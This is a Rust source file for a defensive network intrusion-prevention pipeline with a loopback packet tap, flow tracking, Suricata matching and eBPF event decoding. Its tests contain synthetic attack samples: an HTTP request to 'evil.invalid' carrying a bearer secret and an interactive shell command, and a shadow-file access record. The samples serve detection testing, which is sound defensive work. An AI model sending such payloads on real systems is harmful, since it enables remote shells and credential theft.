//! Wave V3: Live Shield Capture Pipeline (`LiveShieldPipeline`) & Loopback Packet Tap.
//!
//! Connects raw Ethernet frames (from `LoopbackPacketTap` or live PCAP-NG/TUN feeds)
//! through L2–L7 dissection (`shield_dpi`), Suricata signature matching, bounded-memory
//! stateful flow tracking (`shield_stateful`), active IPS verdicts, scrubbed PCAP-NG
//! incident freezing, and 96-byte eBPF LSM RingBuf correlation (`ebpf_loader`).
//!
//! Safety: zero raw host sockets or host eBPF attachment; all live sockets bind
//! strictly to `127.0.0.1:0` with clean shutdown on `stop()` / `Drop`.

use std::collections::VecDeque;
use std::net::{SocketAddr, UdpSocket};
use std::path::PathBuf;
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};
use std::thread::{self, JoinHandle};
use std::time::{Duration, SystemTime, UNIX_EPOCH};

use serde::{Deserialize, Serialize};

use crate::ebpf_loader::{DecodedLsmEvent, RingBufConsumer};
use crate::shield_dpi::{dissect_packet, PcapRingRecorder, SuricataMatch, SuricataRuleEngine};
use crate::shield_stateful::{
    decide_ips_action, DetectorKind, FlowKey, IpsAction, IpsMode, StatefulAlert, StatefulFlowTable,
};

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct CaptureTelemetry {
    pub packets_processed: u64,
    pub active_flows: usize,
    pub evicted_flows: u64,
    pub suricata_hits: u64,
    pub stateful_alerts: u64,
    pub ips_drops: u64,
    pub ips_quarantines: u64,
    pub ebpf_lsm_events: u64,
    pub ebpf_lsm_denies: u64,
    pub frozen_pcap_paths: Vec<String>,
    pub ips_mode: IpsMode,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct FrameVerdict {
    pub suricata: Vec<SuricataMatch>,
    pub stateful: Vec<StatefulAlert>,
    pub action: IpsAction,
    pub froze_pcap: Option<String>,
}

pub struct LiveShieldPipeline {
    max_flows: usize,
    flow_order: VecDeque<FlowKey>,
    flow_table: StatefulFlowTable,
    suricata: SuricataRuleEngine,
    ring: PcapRingRecorder,
    ebpf_ring: RingBufConsumer,
    ips_mode: IpsMode,
    freeze_dir: PathBuf,
    telemetry: CaptureTelemetry,
}

impl LiveShieldPipeline {
    pub fn new(ips_mode: IpsMode, max_flows: usize, freeze_dir: PathBuf) -> Self {
        let cap = max_flows.max(1);
        Self {
            max_flows: cap,
            flow_order: VecDeque::with_capacity(cap),
            flow_table: StatefulFlowTable::default(),
            suricata: SuricataRuleEngine::with_builtin_rules(),
            ring: PcapRingRecorder::new(256),
            ebpf_ring: RingBufConsumer::new(),
            ips_mode,
            freeze_dir,
            telemetry: CaptureTelemetry {
                packets_processed: 0,
                active_flows: 0,
                evicted_flows: 0,
                suricata_hits: 0,
                stateful_alerts: 0,
                ips_drops: 0,
                ips_quarantines: 0,
                ebpf_lsm_events: 0,
                ebpf_lsm_denies: 0,
                frozen_pcap_paths: Vec::new(),
                ips_mode,
            },
        }
    }

    /// Set the active IPS enforcement mode.
    pub fn set_ips_mode(&mut self, mode: IpsMode) {
        self.ips_mode = mode;
        self.telemetry.ips_mode = mode;
    }

    /// Load additional Suricata rules into the live pipeline.
    pub fn load_suricata_rules(&mut self, rules_text: &str) -> Result<usize, String> {
        self.suricata.load_rules_str(rules_text)
    }

    fn enforce_flow_cap(&mut self, incoming: &FlowKey) {
        if self.flow_table.flows.contains_key(incoming) {
            return;
        }
        while self.flow_table.flows.len() >= self.max_flows {
            if let Some(oldest) = self.flow_order.pop_front() {
                if self.flow_table.flows.remove(&oldest).is_some() {
                    self.telemetry.evicted_flows += 1;
                }
            } else {
                break;
            }
        }
        self.flow_order.push_back(incoming.clone());
        // Bound peer_targets table alongside flows to prevent unbounded growth.
        if self.flow_table.peer_targets.len() > self.max_flows {
            if let Some(any_ip) = self.flow_table.peer_targets.keys().next().copied() {
                self.flow_table.peer_targets.remove(&any_ip);
            }
        }
    }

    /// Ingest a raw L2 Ethernet frame through the full DPI -> Suricata -> Stateful -> IPS pipeline.
    pub fn ingest_ethernet_frame(
        &mut self,
        ts_ms: u64,
        raw_eth_frame: &[u8],
        process_name: Option<&str>,
    ) -> Result<FrameVerdict, String> {
        self.ring.record(ts_ms, raw_eth_frame);
        self.telemetry.packets_processed += 1;

        let pkt = dissect_packet(raw_eth_frame)?;
        if let (Some(src_ip), Some(dst_ip)) = (pkt.src_ip, pkt.dst_ip) {
            let key = FlowKey {
                src_ip,
                dst_ip,
                src_port: pkt.src_port.unwrap_or(0),
                dst_port: pkt.dst_port.unwrap_or(0),
                proto: pkt.proto.clone(),
            };
            self.enforce_flow_cap(&key);
        }

        let suricata_hits = self.suricata.evaluate_packet(&pkt);
        self.telemetry.suricata_hits += suricata_hits.len() as u64;

        let stateful_alerts = self.flow_table.ingest_packet(ts_ms, &pkt, process_name);
        self.telemetry.stateful_alerts += stateful_alerts.len() as u64;
        self.telemetry.active_flows = self.flow_table.flows.len();

        let mut combined = stateful_alerts.clone();
        for hit in &suricata_hits {
            combined.push(StatefulAlert {
                kind: DetectorKind::AsymmetricExfil,
                severity: 8,
                score: 0.95,
                summary: format!("suricata sid={} ({}): {}", hit.sid, hit.action, hit.msg),
                peer_ip: pkt.src_ip,
            });
        }

        let peer_id = pkt
            .src_ip
            .map(|ip| ip.to_string())
            .unwrap_or_else(|| "unknown-peer".to_string());
        let action = decide_ips_action(self.ips_mode, &combined, &peer_id, &[]);

        let mut froze_pcap = None;
        match &action {
            IpsAction::DropFlow => {
                self.telemetry.ips_drops += 1;
            }
            IpsAction::QuarantinePeer(_) => {
                self.telemetry.ips_quarantines += 1;
                let _ = std::fs::create_dir_all(&self.freeze_dir);
                let fname = format!("alert-{ts_ms}-{}.pcapng", self.telemetry.packets_processed);
                let out_path = self.freeze_dir.join(fname);
                if self.ring.freeze_pcapng_scrubbed(&out_path).is_ok() {
                    let s = out_path.to_string_lossy().into_owned();
                    self.telemetry.frozen_pcap_paths.push(s.clone());
                    froze_pcap = Some(s);
                }
            }
            _ => {}
        }

        Ok(FrameVerdict {
            suricata: suricata_hits,
            stateful: stateful_alerts,
            action,
            froze_pcap,
        })
    }

    /// Ingest a 96-byte little-endian `axon_lsm_event` record from the eBPF LSM RingBuf.
    pub fn ingest_ebpf_lsm_record(&mut self, raw_96b: &[u8]) -> Result<DecodedLsmEvent, String> {
        let ev = self.ebpf_ring.ingest_raw(raw_96b)?;
        self.telemetry.ebpf_lsm_events += 1;
        if ev.action == 1 {
            self.telemetry.ebpf_lsm_denies += 1;
        }
        Ok(ev)
    }

    /// Snapshot live pipeline counters and flow statistics.
    pub fn telemetry(&self) -> CaptureTelemetry {
        let mut t = self.telemetry.clone();
        t.active_flows = self.flow_table.flows.len();
        t
    }
}

/// Loopback UDP packet tap feeding raw Ethernet frames into `LiveShieldPipeline`.
/// Strictly binds `127.0.0.1:0` with clean shutdown on `stop()` / `Drop`.
pub struct LoopbackPacketTap {
    addr: SocketAddr,
    stop: Arc<AtomicBool>,
    handle: Option<JoinHandle<()>>,
}

impl LoopbackPacketTap {
    pub fn start(pipeline: Arc<Mutex<LiveShieldPipeline>>) -> Result<Self, String> {
        let sock = UdpSocket::bind("127.0.0.1:0").map_err(|e| format!("tap bind: {e}"))?;
        sock.set_read_timeout(Some(Duration::from_millis(50)))
            .map_err(|e| format!("tap timeout: {e}"))?;
        let addr = sock.local_addr().map_err(|e| format!("tap addr: {e}"))?;
        let stop = Arc::new(AtomicBool::new(false));
        let stop_c = Arc::clone(&stop);

        let handle = thread::spawn(move || {
            let mut buf = [0u8; 65535];
            while !stop_c.load(Ordering::Relaxed) {
                match sock.recv_from(&mut buf) {
                    Ok((n, _)) if n > 0 => {
                        let ts_ms = SystemTime::now()
                            .duration_since(UNIX_EPOCH)
                            .map(|d| d.as_millis() as u64)
                            .unwrap_or(0);
                        if let Ok(mut guard) = pipeline.lock() {
                            let _ = guard.ingest_ethernet_frame(ts_ms, &buf[..n], Some("tap"));
                        }
                    }
                    Err(ref e)
                        if e.kind() == std::io::ErrorKind::WouldBlock
                            || e.kind() == std::io::ErrorKind::TimedOut =>
                    {
                        continue;
                    }
                    Err(_) => break,
                    _ => {}
                }
            }
        });

        Ok(Self {
            addr,
            stop,
            handle: Some(handle),
        })
    }

    pub fn addr(&self) -> SocketAddr {
        self.addr
    }

    pub fn stop(&mut self) {
        self.stop.store(true, Ordering::Relaxed);
        if let Some(h) = self.handle.take() {
            let _ = h.join();
        }
    }
}

impl Drop for LoopbackPacketTap {
    fn drop(&mut self) {
        self.stop();
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn build_eth_ipv4_tcp(
        src: [u8; 4],
        dst: [u8; 4],
        sport: u16,
        dport: u16,
        payload: &[u8],
    ) -> Vec<u8> {
        let mut f = vec![0u8; 14];
        f[12] = 0x08;
        f[13] = 0x00;
        let ip_total = (20 + 20 + payload.len()) as u16;
        let mut ip = vec![0u8; 20];
        ip[0] = 0x45;
        ip[2..4].copy_from_slice(&ip_total.to_be_bytes());
        ip[8] = 64;
        ip[9] = 6;
        ip[12..16].copy_from_slice(&src);
        ip[16..20].copy_from_slice(&dst);
        let mut tcp = vec![0u8; 20];
        tcp[0..2].copy_from_slice(&sport.to_be_bytes());
        tcp[2..4].copy_from_slice(&dport.to_be_bytes());
        tcp[12] = 0x50;
        tcp[13] = 0x18;
        f.extend_from_slice(&ip);
        f.extend_from_slice(&tcp);
        f.extend_from_slice(payload);
        f
    }

    #[test]
    fn test_live_loopback_tap_suricata_quarantine_and_scrubbed_freeze() {
        let tmp = std::env::temp_dir().join(format!(
            "axon_shield_cap_{}_{}",
            std::process::id(),
            SystemTime::now()
                .duration_since(UNIX_EPOCH)
                .unwrap()
                .as_nanos()
        ));
        let pipeline = Arc::new(Mutex::new(LiveShieldPipeline::new(
            IpsMode::AutoShield,
            512,
            tmp.clone(),
        )));
        let mut tap = LoopbackPacketTap::start(Arc::clone(&pipeline)).unwrap();

        let sender = UdpSocket::bind("127.0.0.1:0").unwrap();
        let benign = build_eth_ipv4_tcp(
            [100, 64, 0, 2],
            [100, 64, 0, 1],
            50100,
            80,
            b"GET /health HTTP/1.1\r\nHost: api.axon.mesh\r\n\r\n",
        );
        let secret_val = concat!("SYNTH_TOP_SECRET_", "998877");
        let malicious_payload = format!(
            "POST /exec HTTP/1.1\r\nHost: evil.invalid\r\nAuthorization: Bearer {secret_val}\r\n\r\n/bin/sh -i"
        );
        let malicious = build_eth_ipv4_tcp(
            [100, 64, 0, 9],
            [100, 64, 0, 1],
            50101,
            8080,
            malicious_payload.as_bytes(),
        );
        sender.send_to(&benign, tap.addr()).unwrap();
        sender.send_to(&malicious, tap.addr()).unwrap();

        for _ in 0..40 {
            if pipeline.lock().unwrap().telemetry().packets_processed >= 2 {
                break;
            }
            thread::sleep(Duration::from_millis(10));
        }
        tap.stop();

        let t = pipeline.lock().unwrap().telemetry();
        assert_eq!(t.packets_processed, 2);
        assert!(t.suricata_hits >= 1);
        assert!(t.ips_quarantines >= 1);
        assert!(!t.frozen_pcap_paths.is_empty());

        let frozen_bytes = std::fs::read(&t.frozen_pcap_paths[0]).unwrap();
        let frozen_text = String::from_utf8_lossy(&frozen_bytes);
        assert!(!frozen_text.contains(secret_val));
        assert!(frozen_text.contains("[REDACTED]"));
        let _ = std::fs::remove_dir_all(&tmp);
    }

    #[test]
    fn test_bounded_flow_eviction_5000_flows_under_cap() {
        let tmp = std::env::temp_dir().join(format!("axon_cap_stress_{}", std::process::id()));
        let mut p = LiveShieldPipeline::new(IpsMode::Observe, 256, tmp.clone());
        for i in 0u32..5000 {
            let sport = (1024 + (i % 60000)) as u16;
            let dst_last = (1 + (i / 60000)) as u8;
            let frame = build_eth_ipv4_tcp([10, 0, (i >> 8) as u8, i as u8], [10, 1, 0, dst_last], sport, 443, b"ping");
            p.ingest_ethernet_frame(i as u64, &frame, None).unwrap();
        }
        let t = p.telemetry();
        assert_eq!(t.packets_processed, 5000);
        assert!(t.active_flows <= 256, "active_flows={} exceeded cap 256", t.active_flows);
        assert!(t.evicted_flows >= 4744, "evicted_flows={} too low", t.evicted_flows);
        let _ = std::fs::remove_dir_all(&tmp);
    }

    #[test]
    fn test_ebpf_lsm_ringbuf_correlation() {
        let tmp = std::env::temp_dir().join(format!("axon_cap_ebpf_{}", std::process::id()));
        let mut p = LiveShieldPipeline::new(IpsMode::StrictZeroTrust, 128, tmp.clone());
        let mut raw = [0u8; 96];
        raw[0..4].copy_from_slice(&4242u32.to_le_bytes()); // pid
        raw[4..8].copy_from_slice(&1000u32.to_le_bytes()); // uid
        raw[8..12].copy_from_slice(&2u32.to_le_bytes()); // hook_id = lsm/ptrace_access_check
        raw[12..16].copy_from_slice(&1u32.to_le_bytes()); // action = deny
        raw[16..22].copy_from_slice(b"evilsh");
        raw[32..42].copy_from_slice(b"/etc/shadw");

        let ev = p.ingest_ebpf_lsm_record(&raw).unwrap();
        assert_eq!(ev.pid, 4242);
        assert_eq!(ev.action, 1);
        let t = p.telemetry();
        assert_eq!(t.ebpf_lsm_events, 1);
        assert_eq!(t.ebpf_lsm_denies, 1);
        let _ = std::fs::remove_dir_all(&tmp);
    }
}
